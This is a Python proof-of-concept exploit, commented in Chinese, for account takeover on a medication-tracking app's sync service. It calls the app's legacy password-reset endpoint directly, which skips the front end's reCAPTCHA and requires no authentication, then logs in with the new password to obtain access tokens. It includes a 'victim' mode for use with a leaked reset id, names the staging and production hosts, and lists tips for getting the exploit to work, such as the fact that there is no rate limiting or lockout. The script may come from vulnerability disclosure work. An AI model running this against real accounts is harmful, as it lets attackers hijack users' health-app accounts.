#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Medisafe legacy /api/1.0 密码重置链 PoC
  —— 前端重置页有 reCAPTCHA，后端 /api/1.0/user/password/reset 无任何鉴权与验证码校验：
     仅凭重置邮件里的 id(UUID) + 新密码 就能改该 id 所属账号的口令，
     随后 /api/v3/auth/login 用新口令换 RS256 token 完成接管。

适用：Medisafe 同步服务（staging stgsync.medisafeproject.com；生产 sync.medisafeproject.com 同路径，
      但两套库，staging 的 id 打生产只会得到 {"resultCode":0}）。

用法：
  # A. 自控账号（自己收信）：触发重置邮件 -> 从邮件链接里取 id -> 改密 -> 登录自证
  python medisafe_password_reset_ato.py --account you@example.com [--base https://stgsync.medisafeproject.com]

  # B. 只拿到 id（链接泄露 / 日志 / Referer 等）：直接用它改密并验证
  python medisafe_password_reset_ato.py --id 6b6faedb-5389-49d5-859b-f8829a056cf7 \
      --password 'NewPass!2026' --login-account victim@example.com

依赖：pip install requests

判据（三条齐了才算成立）：
  1) POST /api/1.0/user/password/reset -> HTTP 200 + {"resultCode":1}
     （同一 id 二次使用 -> {"resultCode":0}，id 一次性）
  2) POST /api/v3/auth/login（新密码）-> 200，返回 user.id + token.accessToken/refreshToken
  3) 同账号用旧密码登录 -> 401 "Wrong credentials"（确实被改，不是假回显）

要点 / 常见失败原因：
  - 打前端页 /resetpassword/ 会要求 g-recaptcha-response（"Please re-enter your reCAPTCHA."），
    必须直打后端 API 域名（stgsync.*），不要打 stgservices.* 的重置页。
  - reset 请求必须 form-urlencoded，且带 Content-Language: en-US。
  - 目标账号由 id 决定，body 里另外夹带 account= 不起作用（被忽略）。
  - /api/v3/auth/login 的 body 必须 gzip 压缩并带 Content-Encoding: gzip；
    installation.installationId 必须是 UUID v1-5 格式；还要带 Installation-Id 头。
  - resultCode 0 的三种常见原因：id 已被用过（一次性）、id 过期、id 属于另一套库。
  - 本机有 TUN/全局代理/fake-IP 时 requests 用 trust_env=False，curl 加 --noproxy '*'。
  - 该链无速率限制、无失败锁定；resend request 每次生成新 UUID。
  - 只对"能拿到 id"的账号有效；匿名侧可无限次对任意 account 触发真实重置邮件。

取证提醒：id 本身等同于一次改密凭证，报告/落盘按凭据处理，且用后即失效。
"""

import argparse
import gzip
import json
import sys

import requests

DEFAULT_BASE = "https://stgsync.medisafeproject.com"
UA = "okhttp/4.12.0"
INSTALL_ID = "11111111-2222-4333-8444-555555555555"


def build_session():
    s = requests.Session()
    s.trust_env = False          # 本机 TUN/全局代理会污染结论
    s.headers.update({"User-Agent": UA, "Accept": "*/*"})
    return s


def trigger_reset(s, base, account):
    """匿名触发重置邮件（id 不在响应里，只在邮件链接中）"""
    r = s.get(f"{base}/api/1.0/user/password/reset/request",
              params={"account": account}, timeout=20)
    print(f"[trigger] HTTP {r.status_code} :: {r.text[:300]}")
    return r


def set_password(s, base, reset_id, new_password):
    """核心：直打后端 API，无 authtoken / 无 g-recaptcha-response"""
    r = s.post(f"{base}/api/1.0/user/password/reset",
               data={"id": reset_id, "password": new_password},
               headers={"Content-Type": "application/x-www-form-urlencoded",
                        "Content-Language": "en-US"},
               timeout=20)
    print(f"[reset]   HTTP {r.status_code} :: {r.text[:300]}")
    try:
        return r.json().get("resultCode") == 1
    except ValueError:
        return False


def login(s, base, account, password):
    body = {
        "account": account,
        "password": password,
        "installation": {
            "installationId": INSTALL_ID,
            "deviceModel": "Pixel 7",
            "applicationVersion": 9521,
            "os": {"name": "Android", "version": "13"},
        },
        "loginToken": "",
    }
    data = gzip.compress(json.dumps(body, separators=(",", ":")).encode())
    r = s.post(f"{base}/api/v3/auth/login", data=data,
               headers={"Content-Type": "application/json",
                        "Content-Encoding": "gzip",
                        "Installation-Id": INSTALL_ID},
               timeout=20)
    print(f"[login]   HTTP {r.status_code} :: {r.text[:300]}")
    if r.status_code == 200:
        try:
            j = r.json()
            print("[+] 登录成功 userId =", j.get("user", {}).get("id"))
            tok = j.get("token", {}).get("accessToken", "")
            print("[+] accessToken =", (tok[:24] + "...") if tok else "(none)")
            return True
        except ValueError:
            pass
    return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=DEFAULT_BASE)
    ap.add_argument("--account", help="自控账号：先触发重置邮件（id 需自己从邮件里取）")
    ap.add_argument("--id", dest="reset_id", help="重置邮件链接里的 id(UUID)")
    ap.add_argument("--password", default="Reset!Poc2026", help="要设置的新口令")
    ap.add_argument("--login-account", help="登录验证用账号（默认同 --account）")
    ap.add_argument("--old-password", help="可选：旧口令，用于证明已失效（期望 401）")
    a = ap.parse_args()

    s = build_session()

    if a.account and not a.reset_id:
        trigger_reset(s, a.base, a.account)
        print("[*] 去邮箱取 https://<stgservices>/resetpassword?id=<UUID> 里的 UUID，再用 --id 重跑")
        return
    if not a.reset_id:
        ap.error("需要 --id，或 --account 触发发信后自行从邮件取 id")

    if not set_password(s, a.base, a.reset_id, a.password):
        print("[!] resultCode != 1：id 已用过/过期/属于另一套库（staging id 打生产会回 0）")
        sys.exit(1)

    acct = a.login_account or a.account
    if acct and not login(s, a.base, acct, a.password):
        print("[!] 改密后登录失败：确认 account 与 id 指向同一账号，且 login body 已 gzip")
        sys.exit(2)

    if acct and a.old_password:
        print("[*] 旧口令对照（期望 401 Wrong credentials）：")
        login(s, a.base, acct, a.old_password)


if __name__ == "__main__":
    main()